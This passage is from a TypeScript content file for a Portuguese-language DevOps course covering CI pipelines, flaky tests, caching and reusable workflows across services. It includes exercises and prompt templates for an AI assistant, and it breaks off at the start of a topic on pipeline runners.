import type { Topic } from "@/domain/content";
import { defineTopic } from "../blueprint";

export const DV_FASE_03: Topic[] = [
  defineTopic("dv-primeiro-pipeline", {
    summary:
      "Uma máquina que nasce vazia a cada mudança e roda os mesmos comandos que você roda na sua: gatilho, trabalho, passo, leitura da falha e o bloqueio da junção quando algo não passa.",
    why: "“Na minha máquina funciona” costuma ser verdade, e esse é o problema: a sua máquina tem uma ferramenta instalada há meses, um arquivo que não foi para o Git, uma variável que você esqueceu. O pipeline repete a conferência num lugar sem nada disso, para toda mudança e sem depender de alguém lembrar. Ele só ajuda se rodar o mesmo comando que você roda; quando a regra mora apenas no arquivo do fornecedor, cada falha vira tentativa e erro à distância.",
    subtopics: [
      {
        id: "dv-primeiro-pipeline--as-quatro-pecas",
        text: "Gatilho é o que faz começar (uma mudança proposta, uma junção no `main`, um horário). Trabalho, ou job, é um conjunto de passos numa máquina própria; trabalhos diferentes não dividem arquivos. Passo é um comando ou uma peça pronta de terceiros. A máquina que executa se chama runner e, na versão alugada, nasce vazia e é destruída no fim",
      },
      {
        id: "dv-primeiro-pipeline--comando-no-repositorio",
        text: "Escreva `./conferir.sh SERVICO` no repositório e faça o pipeline só chamá-lo. Ele entra em `servicos/SERVICO` e roda o `conferir.sh` de lá: `pytest` para o `bilhete` em Python, `go test ./...` para a `fila` em Go, `npm ci` e `npm test` para o `aviso` em Node.js. Três linguagens, um comando. Mudar de fornecedor passa a ser trocar vinte linhas, e não reescrever a regra",
      },
      {
        id: "dv-primeiro-pipeline--arquivo-do-github",
        text: "No GitHub, o arquivo fica em `.github/workflows/conferir.yml`. O mínimo útil: `on:` com `pull_request` e `push` no `main`; `permissions: contents: read`; um trabalho com `runs-on: ubuntu-24.04` e `timeout-minutes: 10`; o passo `uses: actions/checkout` na versão que a página oficial indicar, porque a máquina não vem com o seu código; e `run: ./conferir.sh bilhete`",
      },
      {
        id: "dv-primeiro-pipeline--passou-aqui-falhou-la",
        text: "Falhou só lá? Procure a diferença, nesta ordem: arquivo que não foi para o Git (`git status --ignored`), ferramenta ausente ou de outra versão, variável de ambiente, fuso, maiúscula em nome de arquivo e ordem dos testes. Uma máquina limpa responde `go: command not found` sem rodeio. Declare a versão das ferramentas em vez de torcer para a da máquina servir",
      },
      {
        id: "dv-primeiro-pipeline--ler-a-falha",
        text: "A tela mostra milhares de linhas e um X vermelho. Vá ao primeiro passo que falhou, desça até a primeira mensagem de erro e ignore o que vem depois, que costuma ser consequência. Rode o mesmo comando na sua máquina antes de mexer no arquivo do pipeline. Se só acontece lá, acrescente um passo que mostre versões e a lista de arquivos, nunca as variáveis, que podem ter segredo",
      },
      {
        id: "dv-primeiro-pipeline--um-por-servico",
        text: 'Uma matriz repete o trabalho para cada item de uma lista: `servico: [bilhete, fila, aviso]`. Com `fail-fast: false`, a falha de um não cancela os outros, e você vê os três resultados de uma vez. Para barrar a junção, crie um trabalho final que dependa dos demais, com `if: always()`, que só o faz rodar mesmo quando eles falham. Nele, ponha `{{ needs.conferir.result }}`, com o cifrão na frente e o nome do seu trabalho no meio, numa variável `RESULTADO` e rode `test "$RESULTADO" = success`. Sem essa linha ele fica verde com os outros vermelhos',
      },
      {
        id: "dv-primeiro-pipeline--barrar-e-guardar",
        text: "Conferência que não barra vira enfeite: marque-a como obrigatória na proteção do `main`. E guarde o que ajuda a investigar, como o relatório de teste, publicado como artefato (arquivo que sobrevive à máquina) com `if: always()`, porque é na falha que você o quer. Dê prazo de validade curto: relatório antigo ocupa espaço e pode conter dado que não devia",
      },
      {
        id: "dv-primeiro-pipeline--conferir-o-proprio-arquivo",
        text: 'O arquivo do pipeline é YAML e tem erros próprios. `actionlint` acha, sem enviar nada, trabalho que depende de outro inexistente, nome de máquina escrito errado e texto de estranho dentro de comando. E a armadilha da fase anterior volta: `run: echo "Título: x"` é recusado por causa dos dois-pontos com espaço; use `run: |` e o comando na linha de baixo',
      },
      {
        id: "dv-primeiro-pipeline--mesma-ideia-outro-nome",
        text: "No GitLab, o arquivo é `.gitlab-ci.yml`, os trabalhos se agrupam em `stages` e cada um roda dentro de uma imagem de contêiner. O Forgejo, que você pode hospedar, lê arquivos parecidos com os do GitHub, em `.forgejo/workflows`. Parecido não é igual: peça pronta que funciona num pode faltar no outro. Com a regra em `conferir.sh`, só a casca muda",
      },
    ],
    tools: [
      "GitHub Actions, em repositório público",
      "`conferir.sh`, um na raiz e um por serviço",
      "`actionlint` para o arquivo do pipeline",
      "ShellCheck para os scripts que ele chama",
    ],
    resources: [
      {
        kind: "documentacao",
        title: "GitHub Actions: entenda as peças",
        url: "https://docs.github.com/pt/actions/get-started/understand-github-actions",
        free: true,
        lang: "pt-BR",
      },
      {
        kind: "documentacao",
        title: "GitHub Actions: sintaxe do arquivo",
        url: "https://docs.github.com/pt/actions/reference/workflows-and-actions/workflow-syntax",
        free: true,
        lang: "pt-BR",
      },
      {
        kind: "ferramenta",
        title: "actionlint: conferidor do arquivo de pipeline",
        url: "https://github.com/rhysd/actionlint",
        free: true,
        lang: "en",
      },
      {
        kind: "documentacao",
        title: "GitLab CI/CD: por onde começar",
        url: "https://docs.gitlab.com/ci/",
        free: true,
        lang: "en",
      },
      {
        kind: "documentacao",
        title: "Forgejo Actions: referência para quem usa",
        url: "https://forgejo.org/docs/latest/user/actions/reference/",
        free: true,
        lang: "en",
      },
    ],
    ai: {
      strategy:
        "O assistente monta um arquivo de pipeline em segundos, com versões de peças que ele lembra e que podem estar velhas. Peça que a lógica fique em script, confira cada peça na página oficial e só aceite o arquivo depois de rodar o mesmo comando na sua máquina.",
      prompt:
        "O pipeline falhou e o mesmo comando passa na minha máquina. Ajude a achar a diferença.\n\nComando: [ex.: ./conferir.sh fila]\nArquivo do pipeline:\n```yaml\n[cole]\n```\nSaída do passo que falhou, do começo dele até 20 linhas depois do primeiro erro, sem segredo:\n```\n[cole]\n```\nNa minha máquina: sistema [x], versões [saída dos comandos --version], saída de `git status --ignored`: [cole]\n\n1. Copie a primeira linha que indica a causa e diga por que as seguintes são consequência.\n2. Liste as diferenças possíveis entre as duas máquinas que explicariam essa linha, da mais provável para a menos, e o que na saída sustenta cada uma.\n3. Para a primeira, dê um comando que eu rodo aqui para reproduzir a falha, por exemplo clonando o repositório em outra pasta e limpando a variável suspeita.\n4. Mostre o conserto no script do repositório, se couber ali; no arquivo do pipeline, só se for assunto da máquina.\n\nNão sugira rodar de novo para ver se passa. Não invente versão de peça pronta: escreva “conferir na página oficial”.",
    },
    challenge:
      "Num repositório público, ponha `bilhete` (Python), `fila` (Go) e `aviso` (Node.js), cada um com uma função pequena, um teste e o seu `conferir.sh`; o código pode vir de um assistente, desde que você o leia. Escreva o `conferir.sh` da raiz e o arquivo do pipeline com matriz e trabalho final. Antes de enviar, clone o repositório em outra pasta e rode tudo ali. Depois proponha três mudanças ruins: um teste quebrado, um arquivo que você “esqueceu” de adicionar ao Git e um YAML torto que o `actionlint` acusa. Entregue o endereço, as três falhas com a primeira linha que importa em cada uma, a prova de que a junção foi barrada e o tempo de cada trabalho.",
    mastery: [
      "Roda na própria máquina exatamente o que o pipeline roda.",
      "Acha a primeira linha que importa numa saída longa e reproduz a falha fora do pipeline.",
      "Barra a junção quando qualquer serviço falha, inclusive quando uma etapa é pulada.",
      "Explica o que mudaria ao levar o mesmo pipeline para outro fornecedor.",
    ],
    selfCheck: [
      {
        question: "Por que não escrever os comandos de teste direto no arquivo do pipeline?",
        answer:
          "Porque aí só o pipeline sabe conferir. Para reproduzir uma falha, você copiaria linhas à mão, com variáveis e pastas diferentes, e cada tentativa exigiria enviar um commit e esperar. Com um script no repositório, a pessoa e a máquina rodam a mesma coisa, o script é revisado como código e trocar de fornecedor não apaga a regra.",
      },
      {
        question: "Um trabalho foi pulado por uma condição. A mudança pode entrar?",
        answer:
          "Depende de como você montou o bloqueio, e é preciso testar. Uma etapa pulada não falhou, e por isso pode não impedir a junção. O trabalho final, que roda sempre e exige que o resultado dos anteriores seja sucesso, fecha a brecha. Prove com uma mudança que force a condição, em vez de confiar na leitura do arquivo.",
      },
    ],
  }),

  defineTopic("dv-ordem-das-conferencias", {
    summary:
      "Colocar cada conferência no lugar certo: o que é barato e certeiro primeiro, o que é caro só quando vale, e o teste que falha às vezes fora do caminho, com dono e prazo.",
    why: "Um pipeline cresce por acréscimo. Cada susto deixa uma conferência nova, nenhuma sai, e um dia a pessoa espera quarenta minutos para saber que faltou uma vírgula. O pior nem é a espera: quando o vermelho aparece sem motivo, todo mundo aprende a clicar em “rodar de novo”, e o defeito de verdade passa junto. Ordem e confiança são o que faz alguém olhar para o resultado e agir.",
    subtopics: [
      {
        id: "dv-ordem-das-conferencias--tabela",
        text: "Monte uma tabela com uma linha por conferência: quanto demora, quando roda, que tipo de defeito pega, quantas vezes acusou nos últimos três meses e quantas dessas eram verdade. Sem ela, a discussão é sobre gosto. A última coluna costuma surpreender: há conferência de dez minutos que nunca achou nada e outra, de cinco segundos, que barra algo toda semana",
      },
      {
        id: "dv-ordem-das-conferencias--barata-e-certeira",
        text: "Primeiro o que responde em segundos e não erra: YAML torto, script com aspas faltando, segredo no arquivo, código que não compila. Depois os testes de função, que não tocam rede nem disco. Por último o que sobe banco e serviço vizinho. Se a primeira falha, pare: não há por que gastar quinze minutos testando código que não compila",
      },
      {
        id: "dv-ordem-das-conferencias--toda-mudanca-ou-noite",
        text: "Nem tudo precisa rodar em toda mudança. Três momentos: a cada mudança, o que protege o tronco em poucos minutos; à noite, o que é demorado, como carga e varredura completa; antes de publicar, o que depende do pacote pronto. O que roda à noite precisa de dono: uma falha noturna que ninguém lê equivale a não ter a conferência, com a conta da máquina junto",
      },
      {
        id: "dv-ordem-das-conferencias--medir-a-oscilacao",
        text: "Teste que oscila passa e falha com o mesmo código. Não discuta impressão, meça: rode-o cem vezes sobre a mesma versão e conte. Uma falha em cem parece pouco, mas quarenta testes assim reprovam cerca de uma rodada em cada três sem defeito nenhum. Anote o comando, a versão e a contagem; sem os três, ninguém consegue saber se o conserto funcionou",
      },
      {
        id: "dv-ordem-das-conferencias--causas-com-conserto",
        text: "As causas são poucas e têm conserto. Ordem: o teste depende do que outro deixou; rode-o sozinho e embaralhado. Relógio: compara com a hora atual e quebra à meia-noite; passe a hora como argumento. Rede: chama um serviço de verdade; use um falso. Estado que sobrou: porta, arquivo ou linha de banco; crie um nome único por teste. Espera fixa: troque `sleep 2` por esperar a condição, com limite",
      },
      {
        id: "dv-ordem-das-conferencias--isolar-com-prazo",
        text: "Achou um que oscila e não dá para consertar hoje: tire-o do caminho que barra, mas continue rodando e registrando. Isolado sem dono nem data é apagado com outro nome, então abra uma tarefa com quem, até quando e o que fica sem proteção enquanto isso. Venceu o prazo, decide-se: consertar ou apagar de verdade",
      },
      {
        id: "dv-ordem-das-conferencias--repetir-ate-passar",
        text: "Repetir sozinho até ficar verde esconde defeito real. Se o `bilhete` vende a mesma vaga duas vezes em metade das execuções, três tentativas passam em sete de cada oito rodadas, e o defeito vai ao ar com selo de aprovado. Se for repetir, registre que a primeira falhou e trate “passou na segunda” como achado, e não como sucesso",
      },
      {
        id: "dv-ordem-das-conferencias--tirar-tambem",
        text: "Conferência também se aposenta. Se em seis meses nunca acusou, repete o que outra já cobre ou só produz aviso que todos ignoram, tire, com um commit que explique o motivo. Um portão com oitocentos avisos amarelos não protege nada: zere, trate como erro só o que você está disposto a barrar e desligue o resto. Cuidado com a que protege contra algo raro e grave",
      },
    ],
    tools: [
      "Uma planilha com tempo, acusações e acertos de cada conferência",
      "Um laço no terminal que repita o teste e conte as falhas",
      "Opção de ordem aleatória do seu executor de testes, como `go test -shuffle=on`",
    ],
    resources: [
      {
        kind: "documentacao",
        title: "DORA: automação de testes",
        url: "https://dora.dev/capabilities/test-automation/",
        free: true,
        lang: "en",
      },
      {
        kind: "documentacao",
        title: "Google Testing Blog: testes que oscilam",
        url: "https://testing.googleblog.com/2016/05/flaky-tests-at-google-and-how-we.html",
        free: true,
        lang: "en",
        note: "Texto de 2016. Leia também a crítica que ele faz à repetição automática.",
      },
      {
        kind: "livro-livre",
        title: "Google SRE: testar para ter confiança",
        url: "https://sre.google/sre-book/testing-reliability/",
        free: true,
        lang: "en",
      },
    ],
    ai: {
      strategy:
        "Dê ao assistente o teste e o registro de uma falha e outra de sucesso; a comparação das duas é onde ele rende. Recuse a sugestão de aumentar espera ou repetir: peça a causa e uma forma de fazer o teste falhar sempre, porque só assim o conserto se prova.",
      prompt:
        "Este teste passa e falha com o mesmo código. Quero a causa, não um jeito de fazê-lo passar.\n\nTeste:\n```\n[cole]\n```\nCódigo testado:\n```\n[cole só o que importa]\n```\nContagem: [n] falhas em [n] execuções, com o comando [comando]. Rodando sozinho: [n] em [n]. Em ordem embaralhada: [n] em [n].\nSaída de uma falha e de um sucesso:\n```\n[cole as duas]\n```\n\n1. Diga o que as contagens já descartam entre: ordem dos testes, relógio, rede, estado que sobrou, dois processos ao mesmo tempo, espera fixa.\n2. Aponte as linhas que sustentam a causa mais provável.\n3. Escreva uma alteração temporária que faça o teste falhar sempre, se essa causa estiver certa. É o experimento que eu vou rodar.\n4. Só então mostre o conserto. Diga se o defeito está no teste ou no programa: se for no programa, o teste estava certo.\n5. Quantas execuções sem falha eu preciso para confiar no conserto, dada a frequência atual? Mostre a conta.\n\nProibido: aumentar tempo de espera, repetir automaticamente, apagar a verificação.",
    },
    challenge:
      "Escreva três testes que oscilam de propósito: um que depende da ordem, um que compara com o relógio e um que usa uma porta fixa. O da ordem só falha embaralhado (`go test -shuffle=on` ou, no Python, o `pytest-randomly`); o da porta, só com duas rodadas ao mesmo tempo, em duas janelas. Rode cada um cem vezes e anote a frequência: `for i in {1..100}; do pytest -q teste.py > /dev/null || echo falhou; done | wc -l` conta as falhas. Conserte pela causa e rode mais cem. Depois monte a tabela de conferências do seu pipeline com tempo, momento, defeito que pega e quantas vezes acusou de verdade; invente um histórico de três meses se o projeto for novo, e diga que é inventado. A partir dela, mude a ordem, mova uma conferência para a noite e aposente outra. Entregue as contagens, a tabela, o tempo até a primeira resposta antes e depois, e o texto do commit que aposentou a conferência.",
    mastery: [
      "Ordena conferências por tempo, tipo de defeito e acerto, com os dados à vista.",
      "Mede a oscilação de um teste e identifica a causa por experimento.",
      "Isola um teste com dono e prazo, sem deixar de registrá-lo.",
      "Justifica a retirada de uma conferência e diz o que fica descoberto.",
    ],
    selfCheck: [
      {
        question: "Um teste falha uma vez em cinquenta. Vale a pena o trabalho de consertar?",
        answer:
          "Sozinho incomoda pouco; o custo está no conjunto e no hábito. Com trinta testes assim, quase metade das rodadas falha sem defeito, e as pessoas passam a repetir por reflexo. Além disso, a oscilação pode ser do programa: dois pedidos ao mesmo tempo que raramente se atropelam no teste vão se atropelar na véspera de feriado. Meça, isole com prazo e procure a causa.",
      },
      {
        question:
          "Por que o que mais demora não deve ficar em primeiro, mesmo sendo o mais importante?",
        answer:
          "Porque a ordem serve para responder cedo. Se o código nem compila, a resposta de cinco segundos já basta, e os quinze minutos seriam gastos sem ensinar nada. O teste caro continua obrigatório; ele só espera os baratos passarem. Quando for possível rodar ao mesmo tempo sem pesar, melhor ainda, mas o aviso que chega primeiro deve vir do que é rápido e certeiro.",
      },
    ],
  }),

  defineTopic("dv-pipeline-rapido", {
    summary:
      "Encurtar o pipeline com medida: achar o caminho mais comprido, dividir testes em partes parecidas, guardar o que não mudou com uma chave correta e parar o que ninguém mais espera.",
    why: "Com cinco minutos de espera, a pessoa fica por ali; com quarenta, abre outra tarefa, e a volta custa mais que os quarenta. Pipeline lento também aumenta o lote, porque ninguém quer esperar três vezes. Só que acelerar por instinto erra o alvo: corta-se um passo que rodava ao lado de outro maior e nada muda. E o atalho mais tentador, guardar resultado para não refazer, traz um risco próprio: aprovar hoje com base no que era verdade ontem.",
    subtopics: [
      {
        id: "dv-pipeline-rapido--medir-antes",
        text: "Anote o tempo de cada passo em dez rodadas e use a mediana, com o pior ao lado. Separe fila (esperando máquina), preparação (baixar código, ferramenta, biblioteca) e trabalho de verdade. É comum descobrir que a preparação pesa mais que os testes, ou que o problema é a fila, e aí nenhum ajuste no arquivo resolve",
      },
      {
        id: "dv-pipeline-rapido--caminho-mais-comprido",
        text: "Quando há trabalhos em paralelo, o total é o caminho mais comprido, e não a soma. Verificação de 2 minutos; depois três testes ao mesmo tempo, de 9, 4 e 3; depois a imagem, 5. Total: 2 + 9 + 5 = 16. Baixar o de 3 para 1 não muda nada. Dividir o de 9 em dois de 5 leva a 12. Desenhe as setas de dependência antes de escolher o que mexer",
      },
      {
        id: "dv-pipeline-rapido--dividir-testes",
        text: "Dividir ajuda quando as partes duram parecido: separar por quantidade de arquivos pode deixar uma parte com 8 minutos e outra com 1, e o total continua 8. Divida pelo tempo medido na última rodada. Cada parte paga de novo a preparação da máquina, então há um ponto em que dividir mais aumenta o total. E testes que dependem da ordem quebram na divisão, o que é bom saber",
      },
      {
        id: "dv-pipeline-rapido--chave-do-cache",
        text: "Cache é uma pasta guardada entre rodadas, achada por uma chave. A chave precisa mudar quando o conteúdo deveria mudar: sistema, versão da linguagem e o resumo do arquivo de trava, que lista as versões exatas das bibliotecas (`hashFiles('**/package-lock.json')`, no GitHub). Chave fixa como `deps` devolve para sempre a pasta do primeiro dia, com biblioteca que você já tirou do projeto",
      },
      {
        id: "dv-pipeline-rapido--cache-que-mente",
        text: "Guarde o que se pode baixar de novo, nunca a conclusão. Pasta de bibliotecas baixadas, sim; pasta com o programa montado ou com “testes já passaram”, só se a ferramenta calcular a chave a partir de todas as entradas. Teste o seu cache: quebre algo que ele deveria perceber e veja se a rodada falha. Tenha também um jeito de rodar sem cache nenhum, e rode assim uma vez por semana",
      },
      {
        id: "dv-pipeline-rapido--cache-nao-e-cofre",
        text: "Quem lê o repositório pode abrir uma mudança e ler o que está no cache, então nada de token ali. No caminho inverso, um cache gravado por código de estranho e lido pelo trabalho que publica leva a sujeira para dentro do pacote. O GitHub limita quais gatilhos gravam no espaço do `main`; ainda assim, o trabalho que publica fica mais seguro montando do zero",
      },
      {
        id: "dv-pipeline-rapido--so-o-afetado",
        text: "Mudou só o texto do `aviso`? Não há razão para testar a `fila`. Use a lista de pastas alteradas para escolher, com três regras de segurança: pasta comum ou pipeline mudou, roda tudo; no `main`, roda tudo; se o cálculo falhar, roda tudo. Economia que falha para o lado de “não testei” sai cara no pior momento",
      },
      {
        id: "dv-pipeline-rapido--cancelar-e-custo",
        text: "Você enviou três correções em dez minutos: só a última interessa. `concurrency` com o nome do ramo e `cancel-in-progress` derruba as antigas. Não faça isso na publicação, porque cancelar no meio pode deixar metade trocada. E ponha a espera em número: 20 mudanças por dia, 12 minutos cada, são 4 horas diárias. É a frase que justifica gastar uma tarde nisso",
      },
    ],
    tools: [
      "Página de tempos de cada execução, no seu servidor de pipeline",
      "`concurrency` e matriz do GitHub Actions",
      "`actions/cache`, com chave feita do arquivo de trava",
    ],
    resources: [
      {
        kind: "documentacao",
        title: "GitHub Actions: cache de dependências",
        url: "https://docs.github.com/pt/actions/reference/workflows-and-actions/dependency-caching",
        free: true,
        lang: "pt-BR",
        note: "Leia como a chave é procurada e quem pode ler de qual ramo.",
      },
      {
        kind: "documentacao",
        title: "GitHub Actions: variações de um trabalho com matriz",
        url: "https://docs.github.com/pt/actions/how-tos/write-workflows/choose-what-workflows-do/run-job-variations",
        free: true,
        lang: "pt-BR",
      },
      {
        kind: "documentacao",
        title: "DORA: integração contínua",
        url: "https://dora.dev/capabilities/continuous-integration/",
        free: true,
        lang: "en",
      },
    ],
    ai: {
      strategy:
        "Entregue os tempos medidos e o desenho das dependências. Sem eles, a resposta será a lista genérica de dicas, e metade atacará passos fora do caminho mais comprido. Peça a economia prevista em minutos antes de aceitar e compare com o medido depois.",
      prompt:
        "Quero encurtar um pipeline atacando só o que muda o tempo total.\n\nTrabalhos, com mediana de 10 rodadas e o pior caso:\n[nome | depende de | fila | preparação | trabalho | pior]\n[uma linha por trabalho]\n\nO que é guardado entre rodadas: [pasta | como a chave é formada | tamanho]\nMudanças por dia: [n]\n\n1. Desenhe em texto o caminho mais comprido e some-o. Confira com o total que eu meço: [minutos]. Se não bater, diga o que falta nos dados.\n2. Proponha no máximo três mudanças, todas nesse caminho. Para cada uma: minutos previstos, novo caminho mais comprido depois dela e o que pode dar errado.\n3. Para cada item guardado entre rodadas: escreva uma situação em que ele devolveria conteúdo velho e a rodada passaria sem dever. Diga como eu testo isso de propósito.\n4. Aponte o que não vale mexer, com o motivo em uma frase.\n5. Calcule quantas horas por semana a equipe deixa de esperar.\n\nNão sugira máquina maior antes de esgotar o resto, nem pular teste sem dizer o que fica descoberto.",
    },
    challenge:
      "Meça dez rodadas do seu pipeline de três serviços e desenhe o caminho mais comprido. Acrescente uma espera artificial de dois minutos num trabalho fora dele e mostre que o total não mudou; depois ponha a mesma espera dentro dele. Guarde a pasta `node_modules` do `aviso` com uma chave fixa, pulando o `npm ci` quando ela for achada, e troque a versão de uma biblioteca por outra que quebra um teste: mostre a rodada passando sem dever. Corrija a chave e mostre a falha aparecendo. Entregue o desenho com os tempos, as duas rodadas do cache lado a lado, o total antes e depois das melhorias e a conta de horas por semana, com o número de mudanças que você supôs.",
    mastery: [
      "Aponta o caminho mais comprido e prevê o efeito de encurtar cada trabalho.",
      "Escreve uma chave de cache que muda quando a dependência muda, e prova.",
      "Mostra um cache errado aprovando uma mudança que deveria falhar.",
      "Escolhe o que rodar pelas pastas alteradas, com regra segura para a dúvida.",
    ],
    selfCheck: [
      {
        question: "Um trabalho caiu de 6 para 2 minutos e o pipeline continua em 16. O que houve?",
        answer:
          "Ele não estava no caminho mais comprido: rodava ao lado de outro que demora mais, e o conjunto só termina quando o mais lento acaba. O tempo de máquina gasto diminuiu, o que pode importar para o custo, mas ninguém recebe a resposta antes. Para reduzir os 16, mexa em quem está no caminho, e recalcule depois, porque ele pode mudar de lugar.",
      },
      {
        question: "Por que não guardar no cache o resultado dos testes e pular os que já passaram?",
        answer:
          "Dá certo só se a chave incluir tudo o que influencia o resultado: código, bibliotecas, versão da linguagem, configuração, sistema. Faltou um item, e o teste é dado como aprovado numa situação que nunca foi testada. Há ferramentas de construção feitas para calcular isso com cuidado. Uma pasta guardada por conta própria com a marca “passou” costuma ser o atalho que aprova o que não devia.",
      },
    ],
  }),

  defineTopic("dv-pipeline-para-muitos", {
    summary:
      "Um pipeline comum para vinte serviços: o que entra no modelo, o que cada serviço declara, como mudar o modelo sem derrubar os vinte e como tratar quem precisa ser diferente.",
    why: "O primeiro pipeline deu trabalho e ficou bom, então foi copiado. Um ano depois há vinte cópias, cada uma com um ajuste, e corrigir uma falha de segurança exige vinte pedidos de mudança. A resposta óbvia, um modelo único que todos chamam, cria o problema inverso: um erro nele para a empresa inteira ao mesmo tempo. O assunto aqui é o meio-termo: dividir o que é igual, versionar o que é dividido e mudar aos poucos.",
    subtopics: [
      {
        id: "dv-pipeline-para-muitos--igual-e-diferente",
        text: "Ponha cinco pipelines lado a lado e marque o que é igual em todos: baixar o código, preparar a linguagem, chamar `./conferir.sh`, montar o pacote, guardar o relatório. Isso vai para o modelo. O que varia (nome do serviço, linguagem, se tem banco no teste) vira entrada. O que só um tem fica nele. Extraia depois de ter três casos reais; com um, você só adivinha",
      },
      {
        id: "dv-pipeline-para-muitos--chamado-por-outro",
        text: "No GitHub, o modelo é um arquivo com o gatilho `workflow_call`, que declara entradas com tipo e os segredos que aceita. Cada serviço fica com meia dúzia de linhas: `uses:` com o endereço do modelo, `dono/repositorio/.github/workflows/modelo.yml@v1`, e `with: servico: bilhete`. O endereço curto, começado por `./`, usa sempre o commit de quem chama e não aceita versão. No GitLab, o equivalente são os componentes. Em ambos, entrada obrigatória ausente precisa falhar na hora, com nome claro",
      },
      {
        id: "dv-pipeline-para-muitos--segredo-por-nome",
        text: "Passe só o segredo que o modelo pede, pelo nome. Repassar todos com `secrets: inherit` é cômodo e entrega ao modelo, e a quem puder alterá-lo, a chave de cada serviço que o chama. O mesmo vale para permissão: o modelo não consegue ter mais poder que o chamador, então declare o mínimo no chamador e trate pedido de aumento como mudança a revisar",
      },
      {
        id: "dv-pipeline-para-muitos--versao-do-modelo",
        text: "O modelo tem versão, como biblioteca. Se todos apontam para o `main` dele, cada commit atinge os vinte sem aviso. Se cada um fixa um commit, ninguém recebe conserto. Um arranjo que funciona: etiquetas por versão, cada serviço fixo em uma, e um robô que abre o pedido de atualização, conferido pelo próprio pipeline do serviço antes de entrar",
      },
      {
        id: "dv-pipeline-para-muitos--mudar-sem-quebrar",
        text: "Para mudar o modelo, vá em ondas: primeiro um serviço de teste, feito só para isso; depois dois voluntários; depois o resto. Mudança que exige algo novo entra opcional, avisa por algumas semanas quem ainda não tem e só então vira obrigatória. Guarde uma lista de quem está em qual versão: “todos já migraram” é uma frase que se confere",
      },
      {
        id: "dv-pipeline-para-muitos--excecao-com-dono",
        text: "O programa do cais precisa de um passo de assinatura que nenhum outro tem. Três saídas: um ponto de extensão no modelo (um script opcional com nome combinado), um modelo próprio só dele ou ficar fora, com dono e motivo escritos. A pior é uma entrada `modo_especial` com dez condições dentro do modelo comum: a partir dali ninguém mais o entende",
      },
      {
        id: "dv-pipeline-para-muitos--quando-esconde-demais",
        text: "O modelo falhou e a pessoa vê uma linha: “erro na etapa 4”. Se para entender ela precisa abrir outro repositório e chamar outra equipe, o modelo esconde demais. Mostre o comando que rodou, deixe reproduzir localmente com `./conferir.sh` e ponha na mensagem de erro o endereço da explicação. Quem usa não precisa conhecer o interior, mas precisa conseguir olhar",
      },
      {
        id: "dv-pipeline-para-muitos--quem-ficou-para-tras",
        text: "Meça uma vez por mês: em que versão cada serviço está, quantos fugiram do modelo e quanto tempo levou a última atualização para chegar a todos. Esse último número diz em quantos dias você corrige uma falha grave nos vinte. Serviço que não muda há um ano é o mais atrasado e o mais esquecido: rode o pipeline dele por agendamento, mesmo sem mudança",
      },
    ],
    tools: [
      "Workflow reutilizável do GitHub ou componente do GitLab",
      "Repositório próprio para o modelo, com etiquetas de versão",
      "Um serviço de teste que existe só para experimentar o modelo",
    ],
    resources: [
      {
        kind: "documentacao",
        title: "GitHub Actions: formas de reaproveitar configuração",
        url: "https://docs.github.com/pt/actions/concepts/workflows-and-actions/reusing-workflow-configurations",
        free: true,
        lang: "pt-BR",
      },
      {
        kind: "documentacao",
        title: "GitHub Actions: reutilizar fluxos de trabalho",
        url: "https://docs.github.com/pt/actions/how-tos/reuse-automations/reuse-workflows",
        free: true,
        lang: "pt-BR",
      },
      {
        kind: "documentacao",
        title: "GitLab: componentes de CI/CD",
        url: "https://docs.gitlab.com/ci/components/",
        free: true,
        lang: "en",
      },
    ],
    ai: {
      strategy:
        "Comparar vinte arquivos parecidos é trabalho que o assistente faz bem. Decidir o que vira entrada, não: ele tende a parametrizar toda diferença, até as que são descuido. Peça a lista de diferenças primeiro e decida você, uma a uma, se é necessidade ou acidente.",
      prompt:
        "Tenho vários pipelines copiados que foram mudando sozinhos. Quero saber o que é diferença de verdade.\n\nArquivos (sem segredo):\n[serviço A]\n```yaml\n[cole]\n```\n[serviço B]\n```yaml\n[cole]\n```\n[serviço C]\n```yaml\n[cole]\n```\n\nEtapa 1, só análise:\n- tabela com uma linha por diferença: onde está, valor em cada serviço, e seu palpite entre “necessidade do serviço”, “versão velha da mesma ideia” e “acidente”, com o indício;\n- diferenças de permissão e de segredo em separado, no topo.\n\nPare aqui e espere eu marcar cada linha com fica, some ou vira entrada.\n\nEtapa 2, depois da minha resposta:\n- o modelo comum com, no máximo, cinco entradas, cada uma com tipo e descrição;\n- como fica o arquivo de cada serviço;\n- a ordem de migração, do menos arriscado para o mais, e como volto um serviço ao arquivo antigo.\n\nNão crie entrada para algo que nenhum serviço usa hoje. Se precisar de mais de cinco, diga qual serviço deveria ficar fora do modelo.",
    },
    challenge:
      "Tire do pipeline dos seus três serviços um modelo comum, em arquivo próprio, com entradas declaradas, e deixe cada serviço com menos de quinze linhas. Dê a ele a etiqueta `v1` e chame-o pelo endereço completo, mesmo que more no mesmo repositório. Agora faça uma mudança que quebra: a `v2` exige um arquivo `dono.txt` por serviço. Introduza em etapas: primeiro avisa, depois obriga, e migre um serviço por vez, mostrando os outros funcionando na `v1` enquanto isso. Simule também uma exceção para o `embarque`. Entregue o modelo, a tabela de quem está em qual versão a cada etapa, a mensagem que o serviço sem `dono.txt` recebe e o motivo escrito da exceção.",
    mastery: [
      "Separa o que é igual do que varia a partir de três pipelines reais.",
      "Muda o modelo comum sem interromper quem ainda usa a versão anterior.",
      "Trata uma exceção sem encher o modelo de condições.",
      "Diz em quantos dias um conserto no modelo chega a todos os serviços.",
    ],
    selfCheck: [
      {
        question: "Por que não apontar todos os serviços para o `main` do modelo comum?",
        answer:
          "Porque cada commit no modelo vira uma mudança simultânea em vinte serviços, sem revisão de nenhum deles. Um erro de digitação para todo mundo, inclusive quem precisa publicar um conserto urgente. Além disso, a mesma versão do serviço pode passar hoje e falhar amanhã sem ter mudado. Com versão fixa e atualização por pedido, cada serviço descobre o problema no próprio pipeline, antes de entrar.",
      },
      {
        question: "Cada serviço fixou uma versão. Que problema novo aparece?",
        answer:
          "O atraso. Sem alguém empurrando, metade fica na versão antiga, e quando surge uma falha grave você descobre que há seis versões em uso. A fixação só funciona com um robô que propõe a atualização, com a lista de quem está em qual versão e com uma data para deixar de aceitar as antigas. Fixar e esquecer é copiar com outro nome.",
      },
    ],
  }),

  defineTopic("dv-onde-o-pipeline-roda", {
    summary:
      "Escolher a máquina que executa o pipeline: alugada do fornecedor ou sua, sempre a mesma ou nova a cada trabalho, com tamanho calculado pela fila e sem herdar sujeira da rodada anterior.",
